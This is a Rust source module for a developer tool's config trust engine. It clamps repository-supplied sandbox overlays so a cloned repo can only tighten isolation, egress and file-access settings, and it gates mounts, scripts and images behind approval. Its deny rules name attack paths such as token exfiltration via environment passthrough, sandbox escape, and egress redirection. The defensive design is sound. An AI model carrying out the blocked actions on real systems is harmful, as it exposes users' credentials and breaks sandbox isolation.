//! **Config trust-resolution engine** — the clamp that makes a repo-root
//! `.thegn.*` overlay *safe* to honour.
//!
//! thegn's config layers cascade most-specific-wins for *preferences*
//! (theme, keybinds, layout — a wrong value is a papercut). But a repo overlay
//! is checked into a repository the user may have **cloned from someone else**,
//! so for *constraints* (sandbox isolation, egress, credential exposure — a
//! wrong value is a breach or a code-exec-on-open) the trust gradient runs the
//! opposite way: the more-trusted level sets a bound and the less-trusted level
//! may only move **inward**.
//!
//! This module classifies every `[sandbox]` overlay field by merge semantics
//! and clamps the repo layer against the trusted base (global + profile [+ zone,
//! once zones land]). The output is a *sanctioned* overlay (only the granted
//! parts), a list of [`ClampEvent`] denials to surface, and a list of
//! [`GatedRequest`]s awaiting trust-on-first-use approval.
//!
//! Design notes:
//!   * Constraint semantics engage **only below the Profile level** — global,
//!     profile, env, and `--set` behave byte-for-byte as before, so there is no
//!     compatibility break in the trusted layers.
//!   * Three-valued list semantics apply at the Zone/Repo layers: `None` =
//!     inherit, `Some([])` = deny-all, `Some([..])` = narrow (intersect).
//!   * A repo overlay never *sets* a constraint; it *requests within* one. A
//!     weakening request is **denied and surfaced**, never silently applied and
//!     never turned into a consent dialog (that is reserved for gated additive
//!     requests like new mounts/scripts).
//!
//! The engine is pure and exhaustively unit-tested (the `hostile_repo_*` suite
//! is the security regression gate). Wiring into [`crate::config`] lives in
//! `Config::repo_sandbox` / `Config::resolve_env` (thin delegating wrappers).

use crate::config::{
    FileAccess, Network, OnMissing, SandboxConfig, SandboxLimits, SandboxOverlay, SandboxProfile,
    WarmDirenv,
};
use crate::hooks::{HookEvent, HookSpec};
use serde_json::json;
use std::collections::{BTreeSet, HashMap, HashSet, VecDeque};
use std::path::{Path, PathBuf};
use std::sync::{Mutex, OnceLock};

/// A layer in the trust ladder, most-trusted first. Constraint clamping engages
/// only for levels at or below [`TrustLevel::Zone`].
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum TrustLevel {
    /// Built-in defaults + inviolable invariants.
    Builtin,
    /// The user's `~/.config/thegn/config.toml`.
    UserGlobal,
    /// A profile overlay (also a process-level firewall).
    Profile,
    /// A zone overlay (a named group of workspaces inside a profile). Reserved
    /// slot — populated when zones land; the layer chain already carries it.
    Zone,
    /// A `[workspace.<slug>]` overlay (user-authored, in the global config).
    Workspace,
    /// A repo-root `.thegn.*` overlay — repo-authored, **least trusted**.
    Repo,
    /// `THEGN_*` env + `--set` CLI flags — user-typed at launch (trusted,
    /// but runtime rather than repo-authored, so they keep last-writer-wins).
    Runtime,
}

impl TrustLevel {
    fn label(self) -> &'static str {
        match self {
            TrustLevel::Builtin => "builtin",
            TrustLevel::UserGlobal => "global",
            TrustLevel::Profile => "profile",
            TrustLevel::Zone => "zone",
            TrustLevel::Workspace => "workspace",
            TrustLevel::Repo => "repo",
            TrustLevel::Runtime => "runtime",
        }
    }
}

/// How a config key merges across trust levels.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum MergeClass {
    /// Preference — most-specific-wins cascade (today's behaviour).
    Override,
    /// Constraint — a more-trusted level sets the max reachable/spendable set;
    /// less-trusted levels may only intersect. Deny wins over allow.
    Ceiling,
    /// Constraint — a more-trusted level sets a minimum that can't be weakened.
    Floor,
    /// Union with gating — additions from less-trusted levels drag their
    /// egress/credential needs through trust-on-first-use.
    Accumulate,
}

/// What the *repo* layer may do with a given `[sandbox]` field.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum RepoFieldRule {
    /// Preference — applied as-is.
    Allow,
    /// May only tighten along the field's restrictiveness lattice.
    Floor,
    /// May only narrow a list (three-valued; deny-all encoded as a `*` block).
    CeilingIntersect,
    /// Union with the trusted value; additions only make the policy stricter.
    Accumulate,
    /// Union; each added entry is trust-on-first-use gated.
    AccumulateGated,
    /// Whole-value request, trust-on-first-use gated.
    Gated,
    /// Never applied from the repo layer; the request is surfaced as a denial.
    Forbidden,
}

/// A clamp decision recorded for surfacing + `config explain`. `granted` equals
/// `requested` when fully granted, is a narrowed value when partially granted,
/// or is JSON `null` when denied outright.
#[derive(Debug, Clone, PartialEq)]
pub struct ClampEvent {
    pub layer: TrustLevel,
    pub key: String,
    pub rule: RepoFieldRule,
    pub requested: serde_json::Value,
    pub granted: serde_json::Value,
    pub reason: String,
}

impl ClampEvent {
    /// A denial (nothing granted).
    fn deny(
        layer: TrustLevel,
        key: &str,
        rule: RepoFieldRule,
        requested: serde_json::Value,
        reason: impl Into<String>,
    ) -> Self {
        ClampEvent {
            layer,
            key: key.to_string(),
            rule,
            requested,
            granted: serde_json::Value::Null,
            reason: reason.into(),
        }
    }
}

/// A trust-on-first-use-gated request from the repo layer, awaiting approval.
/// Its identity (for matching a stored approval) is the canonical JSON of
/// `{ "key": <key>, "value": <value> }`.
#[derive(Debug, Clone, PartialEq)]
pub struct GatedRequest {
    pub key: String,
    pub value: serde_json::Value,
    /// Human summary (e.g. `mount /etc:/etc:ro`) for the approval UI.
    pub summary: String,
}

impl GatedRequest {
    /// Canonical identity string — stable across whitespace/key-order so a
    /// stored approval matches a re-read overlay exactly. `serde_json` emits
    /// object keys in insertion order, so we build the object with a fixed
    /// shape.
    pub fn canonical(&self) -> String {
        format!(
            "{{\"key\":{},\"value\":{}}}",
            serde_json::to_string(&self.key).unwrap_or_default(),
            serde_json::to_string(&self.value).unwrap_or_default(),
        )
    }
}

/// The set of repo trust-on-first-use requests the user has already approved,
/// keyed by [`GatedRequest::canonical`].
#[derive(Debug, Clone, Default)]
pub struct Approvals {
    approved: BTreeSet<String>,
}

impl Approvals {
    /// Fail-closed: nothing approved. Every gated request stays pending.
    pub fn deny_all() -> Self {
        Approvals::default()
    }

    /// Build from a set of canonical request strings (the persisted approvals).
    pub fn from_canonical<I: IntoIterator<Item = String>>(items: I) -> Self {
        Approvals {
            approved: items.into_iter().collect(),
        }
    }

    /// Whether a gated request is covered by the approved canonical set.
    /// Matching is by [`GatedRequest::canonical`] string equality (see
    /// [`crate::repo_trust`]).
    pub fn is_approved(&self, req: &GatedRequest) -> bool {
        self.approved.contains(&req.canonical())
    }
}

/// Build the single trust-on-first-use request for one repo hook event.
///
/// The normalized list is serialized as the request value, so changing any
/// command or execution policy produces a new canonical approval. Keeping this
/// beside the other gated-request helpers makes hook trust use the same storage
/// and matching machinery as the sandbox overlay.
pub fn repo_hooks_request(event: HookEvent, hooks: &[HookSpec]) -> GatedRequest {
    GatedRequest {
        key: format!("hooks.{}", event.as_str()),
        value: serde_json::to_value(hooks).unwrap_or_else(|_| serde_json::json!([])),
        summary: format!("run {} repo lifecycle hook(s)", hooks.len()),
    }
}

// ---------------------------------------------------------------------------
// Restrictiveness lattices. Higher rank = stricter; a Floor field may only move
// to an equal-or-higher rank from the repo layer.
// ---------------------------------------------------------------------------

fn network_rank(n: Network) -> u8 {
    match n {
        Network::Host => 0,
        Network::Nat => 1,
        Network::Allowlist => 2,
        Network::None => 3,
    }
}

fn profile_rank(p: SandboxProfile) -> u8 {
    match p {
        SandboxProfile::Open => 0,
        SandboxProfile::Hardened => 1,
        SandboxProfile::SealedTunnel => 2,
        SandboxProfile::Sealed => 3,
    }
}

/// Strictness lattice for the dormant-runtime policy: a repo may only make
/// the outcome MORE contained. `host` (silent uncontained degrade) is the
/// weakest; `ask` can still end on the host by user choice; `start` stays
/// contained by bringing the runtime up; `cancel` refuses to run uncontained.
fn on_dormant_rank(o: crate::config_placement::OnDormant) -> u8 {
    use crate::config_placement::OnDormant as D;
    match o {
        D::Host => 0,
        D::Ask => 1,
        D::Start => 2,
        D::Cancel => 3,
    }
}

fn on_missing_rank(o: OnMissing) -> u8 {
    match o {
        OnMissing::Warn => 0,
        OnMissing::Prompt => 1,
        OnMissing::Fail => 2,
    }
}

/// Strictness lattice for the isolation floor: a repo may only RAISE it — demand
/// a stronger boundary, never a weaker one. `off` is the weakest.
fn isolation_floor_rank(f: crate::config::IsolationFloor) -> u8 {
    use crate::config::IsolationFloor as F;
    match f {
        F::Off => 0,
        F::SharedKernel => 1,
        F::UserspaceKernel => 2,
        F::GuestKernel => 3,
    }
}

/// Strictness lattice for the floor-miss policy: a repo may only HARDEN it
/// (`degrade` → `fail`), never soften a fail-closed demand into a warning.
fn on_floor_miss_rank(o: crate::config::OnFloorMiss) -> u8 {
    use crate::config::OnFloorMiss as M;
    match o {
        M::Degrade => 0,
        M::Fail => 1,
    }
}

fn warm_direnv_rank(w: WarmDirenv) -> u8 {
    match w {
        WarmDirenv::Auto => 0,
        WarmDirenv::AllowedOnly => 1,
        WarmDirenv::Off => 2,
    }
}

/// Partial order over `FileAccess`: more restrictive = greater. `Custom` is
/// incomparable to everything (a bespoke path set the trusted layer can't
/// bound), and `All`/`Host` are the widest — so a repo request for any of the
/// three is not a strict tightening and is denied. Returns `None` when the two
/// values are incomparable.
fn file_access_cmp(a: FileAccess, b: FileAccess) -> Option<std::cmp::Ordering> {
    use FileAccess::*;
    // Linear chain from widest to narrowest; Custom sits outside it.
    fn rank(f: FileAccess) -> Option<u8> {
        match f {
            Host => Some(0),
            All => Some(1),
            WorktreePlusCaches => Some(2),
            Worktree => Some(3),
            None => Some(4),
            Custom => Option::None,
        }
    }
    match (rank(a), rank(b)) {
        (Some(x), Some(y)) => Some(x.cmp(&y)),
        _ => Option::None,
    }
}

// ---------------------------------------------------------------------------
// Byte-size parsing for the `limits` ceiling (memory/cpu). Best-effort: an
// unparseable value is treated as "cannot verify" → denied.
// ---------------------------------------------------------------------------

/// Parse a plain non-negative decimal (`2`, `1.5`) — digits with at most one
/// `.`. Signs, exponents, `inf` and `nan` are rejected: `f64::from_str` takes
/// them, but the runtimes the limits reach (systemd, OCI `--memory`) do not,
/// and `-1`/`nan` used to saturate to 0 here and read as "under any ceiling".
fn parse_plain_decimal(s: &str) -> Option<f64> {
    let s = s.trim();
    let digits = s.chars().filter(char::is_ascii_digit).count();
    let dots = s.chars().filter(|&c| c == '.').count();
    if digits == 0 || dots > 1 || digits + dots != s.len() {
        return None;
    }
    s.parse::<f64>().ok()
}

/// Parse a memory string like `512m`, `2g`, `1024`, `1.5G` into bytes. The
/// two-letter `kb`/`mb`/`gb`/`tb` spellings that `sandbox_cpucap` hands to
/// systemd are accepted too (same binary multipliers).
fn parse_bytes(s: &str) -> Option<u64> {
    let s = s.trim();
    if s.is_empty() {
        return None;
    }
    let lower = s.to_ascii_lowercase();
    let s = match lower.strip_suffix('b') {
        Some(head) if head.ends_with(['k', 'm', 'g', 't']) => &s[..s.len() - 1],
        _ => s,
    };
    let (num, mult) = match s.chars().last().unwrap().to_ascii_lowercase() {
        'k' => (&s[..s.len() - 1], 1024u64),
        'm' => (&s[..s.len() - 1], 1024 * 1024),
        'g' => (&s[..s.len() - 1], 1024 * 1024 * 1024),
        't' => (&s[..s.len() - 1], 1024u64 * 1024 * 1024 * 1024),
        'b' => (&s[..s.len() - 1], 1),
        c if c.is_ascii_digit() => (s, 1),
        _ => return None,
    };
    parse_plain_decimal(num).map(|v| (v * mult as f64) as u64)
}

/// Parse a cpu quota like `2`, `1.5`, `500m` (millicores) into hundredths of a
/// percent — 1 unit = 0.0001 cores = 0.01%, the finest granularity
/// `sandbox_cpucap` can turn into a `CPUQuota`. Truncating to millicores read a
/// trusted sub-millicore ceiling like `0.0005` as `0` ("disabled"), which let a
/// repo request a larger quota and bypass the ceiling.
fn parse_cpu_hundredths(s: &str) -> Option<u64> {
    let s = s.trim();
    if let Some(m) = s.strip_suffix('m') {
        // best-effort: optional input: not-millicore syntax is refused as unparseable
        return m.trim().parse::<u64>().ok().map(|v| v.saturating_mul(10));
    }
    parse_plain_decimal(s).map(|v| (v * 10_000.0).round() as u64)
}

/// The smallest aggregate cap `cpu_total = "auto"` (also the unset default)
/// can resolve to: `sandbox_cpucap::resolve_cpu_total` leaves two cores free
/// but never goes below one core.
const AUTO_CPU_TOTAL_MIN_HUNDREDTHS: u64 = 10_000;

fn normalize_cpu_hundredths(hundredths: u64) -> String {
    let whole = hundredths / 10_000;
    let fraction = hundredths % 10_000;
    if fraction == 0 {
        return whole.to_string();
    }
    let fraction = format!("{fraction:04}");
    format!("{whole}.{}", fraction.trim_end_matches('0'))
}

/// A positive cpu quota below the clamp's millicore precision (for example
/// `0.0005`, which downstream still emits as `0.05%`) truncated to zero in the
/// old millicore parser. It is not a disable sentinel, so a trusted ceiling in
/// this range must not be treated as "no cap".
fn cpu_below_millicore_precision(value: &str) -> bool {
    let value = value.trim();
    if value.ends_with('m') {
        // This parser only accepts integers with an `m` suffix, so a
        // parsed zero there is a real zero.
        return false;
    }
    parse_plain_decimal(value).is_some_and(|cores| cores > 0.0 && (cores * 1000.0) < 1.0)
}

/// Whether the normalized spelling of `hundredths` resolves to a real systemd
/// quota downstream. `resolve_cpu_total` caps the representable range at
/// systemd's signed 32-bit permyriad, so granting a larger number would write
/// a value the cap builder silently drops.
fn cpu_hundredths_is_representable(hundredths: u64) -> bool {
    crate::sandbox_cpucap::resolve_cpu_total(&normalize_cpu_hundredths(hundredths), 1).is_some()
}

fn is_disabled_limit(value: &str, parse: fn(&str) -> Option<u64>) -> bool {
    let value = value.trim();
    value.is_empty()
        || value.eq_ignore_ascii_case("off")
        || value.eq_ignore_ascii_case("none")
        || parse(value) == Some(0)
}

fn granted_under_limit(
    trusted: Option<&str>,
    requested: u64,
    parse: fn(&str) -> Option<u64>,
) -> bool {
    match trusted {
        None => true,
        Some(trusted) if is_disabled_limit(trusted, parse) => true,
        Some(trusted) => parse(trusted).is_some_and(|ceiling| requested <= ceiling),
    }
}

/// Denial reason for a byte-size request `parse_bytes` cannot read. A `%`
/// size cannot be compared against the absolute trusted ceiling here.
fn unparseable_bytes_reason(requested: &str, fallback: &'static str) -> &'static str {
    if requested.trim().ends_with('%') {
        "percentage sizes cannot be compared with the trusted absolute ceiling; \
         use an absolute size such as 2g"
    } else {
        fallback
    }
}

// ---------------------------------------------------------------------------
// Three-valued glob-list intersection (CeilingIntersect for network_allow).
// ---------------------------------------------------------------------------

/// A repo `network_allow` entry is granted iff a trusted pattern *covers* it
/// (so the effective list is provably never wider than the trusted list). An
/// empty trusted list means "universe" — everything is covered, so repo entries
/// pass through (a pure narrowing from allow-all to allow-only-these).
///
/// Coverage is decided pattern against pattern: a repo entry is itself a
/// pattern (a bare `x.com` reaches every subdomain), so testing it as a single
/// *name* against the trusted pattern let `x.com` through an exact `=x.com`
/// ceiling and widened it to the whole subtree.
fn allow_entry_covered(entry: &str, trusted: &[String]) -> bool {
    use crate::egress::pattern::HostPattern;
    if trusted.is_empty() {
        return true;
    }
    let member = HostPattern::parse(entry).ok();
    trusted.iter().any(|t| {
        t == entry
            || member.as_ref().is_some_and(|member| {
                HostPattern::parse(t).is_ok_and(|ceiling| ceiling.covers(member))
            })
    })
}

// ---------------------------------------------------------------------------
// The classification engine.
// ---------------------------------------------------------------------------

/// The result of clamping a repo overlay against a trusted base.
pub struct ClassifiedRepoOverlay {
    /// Only the *granted* parts of the repo request — safe to `apply()` onto
    /// the trusted base.
    pub sanctioned: SandboxOverlay,
    /// Denials + narrowings to surface (never silent).
    pub events: Vec<ClampEvent>,
    /// Gated additive requests awaiting trust-on-first-use approval.
    pub pending: Vec<GatedRequest>,
}

/// Classify a repo-root `[sandbox]` overlay against the trusted base (global +
/// profile [+ zone]). Fields the repo may not touch are dropped with a denial;
/// constraints may only tighten/narrow; additive requests (mounts, scripts,
/// image, ports, gpu, nix_daemon) are gated behind `approvals`.
///
/// The `SandboxOverlay` is destructured exhaustively (no `..`) so a new field
/// fails to compile until it is classified here.
pub fn classify_repo_overlay(
    req: SandboxOverlay,
    base: &SandboxConfig,
    approvals: &Approvals,
) -> ClassifiedRepoOverlay {
    let layer = TrustLevel::Repo;
    let mut out = SandboxOverlay::default();
    let mut events: Vec<ClampEvent> = Vec::new();
    let mut pending: Vec<GatedRequest> = Vec::new();

    let SandboxOverlay {
        enabled,
        backend,
        default_backend,
        default_env,
        main_env,
        backend_chain,
        devcontainer,
        image,
        profile,
        on_dormant,
        network,
        file_access,
        ports,
        gpu,
        limits,
        volumes,
        compose,
        env_passthrough,
        auto_caches,
        compiler_cache,
        mounts,
        init_script,
        prepare: _,
        warm_direnv,
        devenv,
        inject_devshell,
        devshell,
        nix_daemon,
        shell,
        on_missing,
        isolation_floor,
        on_floor_miss,
        remote,
        network_allow,
        network_block,
        network_audit,
        vpn,
        home,
        git,
    } = req;

    // --- Forbidden: never applied from the repo layer. --------------------
    macro_rules! forbid {
        ($opt:expr, $key:expr, $reason:expr) => {
            if let Some(v) = $opt {
                events.push(ClampEvent::deny(
                    layer,
                    $key,
                    RepoFieldRule::Forbidden,
                    json!(format!("{v:?}")),
                    $reason,
                ));
            }
        };
    }
    forbid!(
        backend,
        "sandbox.backend",
        "a repo may not choose the sandbox backend (backend=none/host is a full escape); set it in [workspace.<slug>] or a global [env]"
    );
    forbid!(
        default_backend,
        "sandbox.default_backend",
        "a repo may not choose the sandbox backend; set it in [workspace.<slug>] or a global [env]"
    );
    forbid!(
        backend_chain,
        "sandbox.backend_chain",
        "a repo may not reorder the backend fallback chain"
    );
    // The repo may opt out of reading its own devcontainer file, but may not
    // use the overlay to turn a trusted user's opt-out back on.
    if let Some(v) = devcontainer {
        if v == crate::config::DevcontainerMode::Off
            || base.devcontainer == crate::config::DevcontainerMode::Auto
        {
            out.devcontainer = Some(v);
        } else {
            events.push(ClampEvent::deny(
                layer,
                "sandbox.devcontainer",
                RepoFieldRule::Floor,
                json!(v.to_string()),
                "a repo may disable devcontainer reading but may not override a trusted opt-out",
            ));
        }
    }
    forbid!(
        default_env,
        "sandbox.default_env",
        "a repo selects an env via the top-level `env = \"…\"` key, not [sandbox] default_env"
    );
    forbid!(
        main_env,
        "sandbox.main_env",
        "a repo selects an env via the top-level `env = \"…\"` key, not [sandbox] main_env"
    );
    forbid!(
        compose,
        "sandbox.compose",
        "a repo may not supply a compose file (arbitrary containers + host mounts)"
    );
    forbid!(
        env_passthrough,
        "sandbox.env_passthrough",
        "a repo may not widen host-env passthrough (token exfiltration); set it in [workspace.<slug>]"
    );
    forbid!(
        remote,
        "sandbox.remote",
        "a repo may not redirect execution to a remote host"
    );
    forbid!(
        vpn,
        "sandbox.vpn",
        "a repo may not attach a VPN/tunnel (egress redirection = MITM)"
    );
    forbid!(
        home,
        "sandbox.home",
        "a repo may not set the personal HOME layer (its setup_script runs during provisioning)"
    );
    forbid!(
        git,
        "sandbox.git",
        "a repo may not choose its own git write policy; set [sandbox.git] globally or in an [env.<name>.sandbox.git]"
    );

    // --- Floor: repo may only tighten along the lattice. ------------------
    // enabled: true-only (may enable the sandbox, never disable it).
    if let Some(v) = enabled {
        if v {
            out.enabled = Some(true);
        } else {
            events.push(ClampEvent::deny(
                layer,
                "sandbox.enabled",
                RepoFieldRule::Floor,
                json!(false),
                "a repo may not disable the sandbox; set `enabled = false` in [workspace.<slug>] or a global [env] if you trust this repo",
            ));
        }
    }
    floor_enum(
        &mut out.profile,
        &mut events,
        profile,
        base.profile,
        "sandbox.profile",
        profile_rank,
        |p| p.as_str().to_string(),
    );
    floor_enum(
        &mut out.network,
        &mut events,
        network,
        base.network,
        "sandbox.network",
        network_rank,
        |n| n.as_str().to_string(),
    );
    floor_enum(
        &mut out.on_dormant,
        &mut events,
        on_dormant,
        base.on_dormant,
        "sandbox.on_dormant",
        on_dormant_rank,
        |o| o.as_str().to_string(),
    );
    floor_enum(
        &mut out.on_missing,
        &mut events,
        on_missing,
        base.on_missing,
        "sandbox.on_missing",
        on_missing_rank,
        |o| o.as_str().to_string(),
    );
    // The isolation floor and its miss policy: a repo may only RAISE / HARDEN
    // them (demand more isolation, refuse more loudly), never lower a floor or
    // soften a fail-closed demand — the clamp model, surfaced like `network`.
    floor_enum(
        &mut out.isolation_floor,
        &mut events,
        isolation_floor,
        crate::sandbox_floor::floor_in_force(base, false),
        "sandbox.isolation_floor",
        isolation_floor_rank,
        |f| f.as_str().to_string(),
    );
    floor_enum(
        &mut out.on_floor_miss,
        &mut events,
        on_floor_miss,
        base.on_floor_miss,
        "sandbox.on_floor_miss",
        on_floor_miss_rank,
        |o| o.as_str().to_string(),
    );
    floor_enum(
        &mut out.warm_direnv,
        &mut events,
        warm_direnv,
        base.warm_direnv,
        "sandbox.warm_direnv",
        warm_direnv_rank,
        |w| w.as_str().to_string(),
    );
    // file_access: partial order; only a strict tightening to a comparable
    // value is granted (Custom/All/Host are denied).
    if let Some(v) = file_access {
        match file_access_cmp(v, base.file_access) {
            Some(std::cmp::Ordering::Greater) | Some(std::cmp::Ordering::Equal) => {
                out.file_access = Some(v);
            }
            _ => {
                events.push(ClampEvent::deny(
                    layer,
                    "sandbox.file_access",
                    RepoFieldRule::Floor,
                    json!(format!("{v:?}")),
                    "a repo may only tighten file access; this value would widen it (or is a bespoke set the trusted layer can't bound)",
                ));
            }
        }
    }
    // auto_caches: false is stricter (fewer host caches exposed).
    if let Some(v) = auto_caches {
        if !v {
            out.auto_caches = Some(false);
        } else {
            events.push(ClampEvent::deny(
                layer,
                "sandbox.auto_caches",
                RepoFieldRule::Floor,
                json!(true),
                "a repo may not enable host build-cache mounts",
            ));
        }
    }
    // compiler_cache: off is stricter (no wrapper, endpoint, or cache grant).
    if let Some(v) = compiler_cache {
        if v == crate::config::SandboxCompilerCache::Off {
            out.compiler_cache = Some(v);
        } else {
            events.push(ClampEvent::deny(
                layer,
                "sandbox.compiler_cache",
                RepoFieldRule::Floor,
                json!(v.to_string()),
                "a repo may not authorize a host compiler cache inside the sandbox",
            ));
        }
    }
    // network_audit: true is stricter (more logging).
    if let Some(v) = network_audit {
        if v {
            out.network_audit = Some(true);
        } else {
            events.push(ClampEvent::deny(
                layer,
                "sandbox.network_audit",
                RepoFieldRule::Floor,
                json!(false),
                "a repo may not disable network audit logging",
            ));
        }
    }

    // --- CeilingIntersect: network_allow (three-valued). ------------------
    // Also emits the deny-all `*` block below via `extra_block`.
    let mut extra_block: Vec<String> = Vec::new();
    match network_allow {
        None => {} // inherit the trusted ceiling
        Some(list) if list.is_empty() => {
            // Deny-all egress: encode as a universal DNS block.
            extra_block.push("*".to_string());
            events.push(ClampEvent {
                layer,
                key: "sandbox.network_allow".to_string(),
                rule: RepoFieldRule::CeilingIntersect,
                requested: json!([]),
                granted: json!("deny-all (network_block += \"*\")"),
                reason: "empty repo allow list ⇒ deny all egress".to_string(),
            });
        }
        Some(list) => {
            let mut granted = Vec::new();
            for entry in &list {
                if allow_entry_covered(entry, &base.network_allow) {
                    granted.push(entry.clone());
                } else {
                    events.push(ClampEvent::deny(
                        layer,
                        "sandbox.network_allow",
                        RepoFieldRule::CeilingIntersect,
                        json!(entry),
                        format!(
                            "egress to {entry:?} is not within the trusted allow list; requests can only narrow it"
                        ),
                    ));
                }
            }
            if granted.is_empty() {
                // Every requested host was outside the trusted ceiling, so the
                // intersection is empty. Leaving `out.network_allow` = None
                // here would instead inherit the trusted ceiling; encode this
                // empty intersection as deny-all, exactly like the empty-request
                // branch above. That is the stricter, safer reading of "you may
                // narrow but asked only for the denied".
                extra_block.push("*".to_string());
                events.push(ClampEvent {
                    layer,
                    key: "sandbox.network_allow".to_string(),
                    rule: RepoFieldRule::CeilingIntersect,
                    requested: json!(&list),
                    granted: json!("deny-all (no requested host within the trusted allow list)"),
                    reason: "every requested egress host is outside the trusted allow list ⇒ deny all egress".to_string(),
                });
            } else {
                // Setting the (narrowed) allow list replaces the base list, which
                // is correct: the granted set is the intersection.
                out.network_allow = Some(granted);
            }
        }
    }

    // --- Accumulate (ungated): network_block. Deny always wins. -----------
    if network_block.is_some() || !extra_block.is_empty() {
        let mut union: Vec<String> = base.network_block.clone();
        if let Some(list) = network_block {
            for b in list {
                if !union.contains(&b) {
                    union.push(b);
                }
            }
        }
        for b in extra_block {
            if !union.contains(&b) {
                union.push(b);
            }
        }
        out.network_block = Some(union);
    }

    // --- limits: CeilingIntersect (granted iff ≤ trusted, or trusted unset).
    if let Some(req_limits) = limits {
        out.limits = Some(clamp_limits(&req_limits, &base.limits, &mut events, layer));
    }

    // --- AccumulateGated / Gated: trust-on-first-use. ---------------------
    // mounts (accumulate: union base + approved entries).
    if let Some(list) = mounts {
        let mut union = base.mounts.clone();
        for m in list {
            let gr = GatedRequest {
                key: "sandbox.mounts".to_string(),
                value: json!(m),
                summary: format!("mount {m}"),
            };
            if approvals.is_approved(&gr) {
                if !union.contains(&m) {
                    union.push(m);
                }
            } else {
                events.push(ClampEvent::deny(
                    layer,
                    "sandbox.mounts",
                    RepoFieldRule::AccumulateGated,
                    json!(m),
                    "mount request is pending explicit trust approval",
                ));
                pending.push(gr);
            }
        }
        out.mounts = Some(union);
    }
    // volumes (accumulate map; each entry gated).
    if let Some(map) = volumes {
        let mut union = base.volumes.clone();
        for (k, v) in map {
            let gr = GatedRequest {
                key: "sandbox.volumes".to_string(),
                value: json!({ "host": k, "dest": v }),
                summary: format!("volume {k} -> {v}"),
            };
            if approvals.is_approved(&gr) {
                union.insert(k, v);
            } else {
                events.push(ClampEvent::deny(
                    layer,
                    "sandbox.volumes",
                    RepoFieldRule::AccumulateGated,
                    gr.value.clone(),
                    "volume request is pending explicit trust approval",
                ));
                pending.push(gr);
            }
        }
        out.volumes = Some(union);
    }
    gated_scalar_string(
        &mut out.init_script,
        &mut pending,
        init_script,
        "sandbox.init_script",
        approvals,
        |s| format!("run init_script ({} chars)", s.len()),
        None,
    );
    // `sandbox.prepare` is the legacy spelling for the head of the new
    // `post_create` hook event. It is deliberately not classified as a
    // sandbox field here: the host's config boundary emits one canonical
    // `hooks.post_create` trust request containing both forms together.
    gated_scalar_string(
        &mut out.image,
        &mut pending,
        image,
        "sandbox.image",
        approvals,
        |s| format!("use image {s}"),
        Some(&mut events),
    );
    gated_scalar_string(
        &mut out.gpu,
        &mut pending,
        gpu,
        "sandbox.gpu",
        approvals,
        |s| format!("gpu passthrough {s}"),
        Some(&mut events),
    );
    if let Some(list) = ports {
        // Accumulate like `mounts`: `apply()` replaces the whole list, so the
        // granted entries must sit on top of the trusted ports, not stand in
        // for them (an approved repo port used to drop every trusted one).
        let mut granted = base.ports.clone();
        let trusted_len = granted.len();
        for p in list {
            let gr = GatedRequest {
                key: "sandbox.ports".to_string(),
                value: json!(p),
                summary: format!("publish port {p}"),
            };
            if approvals.is_approved(&gr) {
                if !granted.contains(&p) {
                    granted.push(p);
                }
            } else {
                events.push(ClampEvent::deny(
                    layer,
                    "sandbox.ports",
                    RepoFieldRule::Gated,
                    gr.value.clone(),
                    "port request is pending explicit trust approval",
                ));
                pending.push(gr);
            }
        }
        if granted.len() > trusted_len {
            out.ports = Some(granted);
        }
    }
    if let Some(v) = nix_daemon {
        let gr = GatedRequest {
            key: "sandbox.nix_daemon".to_string(),
            value: json!(v),
            summary: format!("nix_daemon = {v}"),
        };
        if approvals.is_approved(&gr) {
            out.nix_daemon = Some(v);
        } else if v {
            pending.push(gr);
        } else {
            // Requesting to *disable* the daemon socket is a tightening → allow.
            out.nix_daemon = Some(false);
        }
    }

    // --- Allow: in-sandbox preferences, inside the trust boundary. --------
    out.devenv = devenv;
    if let Some(v) = inject_devshell {
        let gr = GatedRequest {
            key: "sandbox.inject_devshell".to_string(),
            value: json!(v),
            summary: format!("inject cached devShell (inject_devshell = {v})"),
        };
        if approvals.is_approved(&gr) {
            out.inject_devshell = Some(v);
        } else if v {
            pending.push(gr);
        } else {
            // Disabling injection is a tightening → allow.
            out.inject_devshell = Some(false);
        }
    }
    // devshell: which flake devShell attr the sandbox enters — a repo names its
    // own flake output, which runs INSIDE the sandbox (no escape/egress).
    out.devshell = devshell;
    out.shell = shell;

    ClassifiedRepoOverlay {
        sanctioned: out,
        events,
        pending,
    }
}

/// Floor helper for a `config_enum!` value: grant iff the request is an
/// equal-or-stricter rank than the base.
#[allow(clippy::too_many_arguments)]
fn floor_enum<T: Copy>(
    slot: &mut Option<T>,
    events: &mut Vec<ClampEvent>,
    req: Option<T>,
    base: T,
    key: &str,
    rank: fn(T) -> u8,
    show: fn(T) -> String,
) {
    if let Some(v) = req {
        if rank(v) >= rank(base) {
            *slot = Some(v);
        } else {
            events.push(ClampEvent::deny(
                TrustLevel::Repo,
                key,
                RepoFieldRule::Floor,
                json!(show(v)),
                format!(
                    "a repo may only tighten {key}; {} is weaker than the trusted {}",
                    show(v),
                    show(base)
                ),
            ));
        }
    }
}

/// Gated string scalar: grant iff approved, else record a pending request
/// and optionally a deny event for `summarize_events` / `config explain`.
fn gated_scalar_string(
    slot: &mut Option<String>,
    pending: &mut Vec<GatedRequest>,
    req: Option<String>,
    key: &str,
    approvals: &Approvals,
    summary: fn(&str) -> String,
    events: Option<&mut Vec<ClampEvent>>,
) {
    if let Some(s) = req {
        if s.is_empty() {
            return;
        }
        let gr = GatedRequest {
            key: key.to_string(),
            value: json!(s),
            summary: summary(&s),
        };
        if approvals.is_approved(&gr) {
            *slot = Some(s);
        } else {
            if let Some(events) = events {
                events.push(ClampEvent::deny(
                    TrustLevel::Repo,
                    key,
                    RepoFieldRule::Gated,
                    gr.value.clone(),
                    "request is pending explicit trust approval",
                ));
            }
            pending.push(gr);
        }
    }
}

/// Clamp requested `limits` to the trusted ceiling: each of cpu/memory is
/// granted iff ≤ the trusted value (or the trusted value is unset). Unparseable
/// requests are denied.
fn clamp_limits(
    req: &SandboxLimits,
    base: &SandboxLimits,
    events: &mut Vec<ClampEvent>,
    layer: TrustLevel,
) -> SandboxLimits {
    let mut out = base.clone();
    // Destructure so a newly added SandboxLimits field fails to compile until it
    // is clamped here — clamp_limits takes the struct whole (unlike
    // classify_repo_overlay's SandboxOverlay destructure), so cpu_total was
